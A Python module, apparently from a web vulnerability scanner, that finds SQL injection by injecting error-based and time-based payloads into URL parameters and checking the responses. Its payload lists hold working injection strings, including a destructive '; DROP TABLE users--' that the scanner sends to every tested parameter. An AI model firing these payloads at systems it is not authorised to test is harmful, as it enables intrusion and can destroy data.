"""
Module: sqli - SQL Injection detection (error-based + time-based blind)
"""

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import time

ERROR_PAYLOADS = [
    "'",
    "''",
    "`",
    "\"",
    "\\",
    "%27",
    "1' OR '1'='1",
    "1 OR 1=1--",
    "' OR 1=1--",
    "' OR 'x'='x",
    "'; DROP TABLE users--",
    "1; SELECT SLEEP(0)--",
]

ERROR_SIGNATURES = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "syntax error",
    "pg_query",
    "sqlite3.operationalerror",
    "ora-01756",
    "microsoft ole db provider for sql server",
    "odbc sql server driver",
    "jdbc exception",
    "sqlexception",
    "[sql server]",
    "mysql_fetch",
    "pg_exec",
]

TIME_PAYLOADS = [
    "1; SELECT SLEEP(5)--",
    "1' AND SLEEP(5)--",
    "1; WAITFOR DELAY '0:0:5'--",
    "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
]


def _inject_param(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


def run(urls, config, requester, logger):
    findings = []
    tested = set()

    for url in urls:
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        if not params:
            continue

        for param in params:
            key = f"{url}:{param}"
            if key in tested:
                continue
            tested.add(key)

            # Error-based
            for payload in ERROR_PAYLOADS:
                test_url = _inject_param(url, param, payload)
                resp = requester.get(test_url)
                if not resp:
                    continue
                body_lower = resp["text"].lower()
                for sig in ERROR_SIGNATURES:
                    if sig in body_lower:
                        findings.append({
                            "module": "sqli",
                            "severity": "Critical",
                            "url": test_url,
                            "title": f"SQL Injection (Error-Based): param={param}",
                            "description": f"SQL error signature detected in response for parameter '{param}'.",
                            "evidence": f"Payload: {payload} | Signature: '{sig}'",
                        })
                        tested.add(key)
                        break

            # Time-based blind
            for payload in TIME_PAYLOADS:
                test_url = _inject_param(url, param, payload)
                start = time.time()
                resp = requester.get(test_url)
                elapsed = time.time() - start
                if resp and elapsed >= 4.5:
                    findings.append({
                        "module": "sqli",
                        "severity": "Critical",
                        "url": test_url,
                        "title": f"SQL Injection (Time-Based Blind): param={param}",
                        "description": f"Response delayed {elapsed:.2f}s suggesting blind SQLi in parameter '{param}'.",
                        "evidence": f"Payload: {payload} | Delay: {elapsed:.2f}s",
                    })
                    break

    return findings
